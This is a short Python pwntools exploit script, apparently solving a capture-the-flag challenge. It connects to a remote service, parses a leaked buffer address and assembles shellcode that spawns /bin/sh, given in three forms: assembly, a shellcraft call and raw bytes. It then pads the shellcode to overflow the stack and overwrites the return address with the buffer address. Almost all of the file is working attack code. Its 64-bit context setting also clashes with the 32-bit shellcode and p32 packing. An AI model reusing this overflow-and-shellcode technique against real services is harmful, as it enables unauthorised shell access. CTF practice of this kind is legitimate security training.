from pwn import *
context(log_level = 'debug', arch = 'amd64')

p = remote('node5.anna.nssnode.cn', 25677)

# 0x00000000004012e3 : pop rdi ; ret
# 0x000000000040101a : ret

'''
.bss:00000000004040A0                 public buff
.bss:00000000004040A0 ; char buff[256]
.bss:00000000004040A0 buff            db 100h dup(?)          ; DATA XREF: main+B0↑o
.bss:00000000004040A0 _bss            ends
.bss:00000000004040A0
'''


p.recvuntil("What's this:")
buf_addr = int(p.recvuntil("?")[:-1],16)

print("buf_addr:%#x" %buf_addr)

#shellcode = asm(shellcraft.sh())
shellcode = asm("""
 xor ecx, ecx
 mul ecx
 push ecx
 push 0x68732f2f 
 push 0x6e69622f
 mov ebx, esp
 mov al, 11
 int 0x80
""")

shellcode1 = asm(shellcraft.sh())

shellcode2 = b"\x31\xc9\xf7\xe1\x51\x68\x2f\x2f" \
             b"\x73\x68\x68\x2f\x62\x69\x6e\x89" \
             b"\xe3\xb0\x0b\xcd\x80" 

# 使用 0x88 + 0x4 左对齐的方式填充溢出，开头为shellcode,后面为多余的垃圾字符，填充A
payload = shellcode2.ljust(0x88 + 0x4,b"A")
payload += p32(buf_addr)



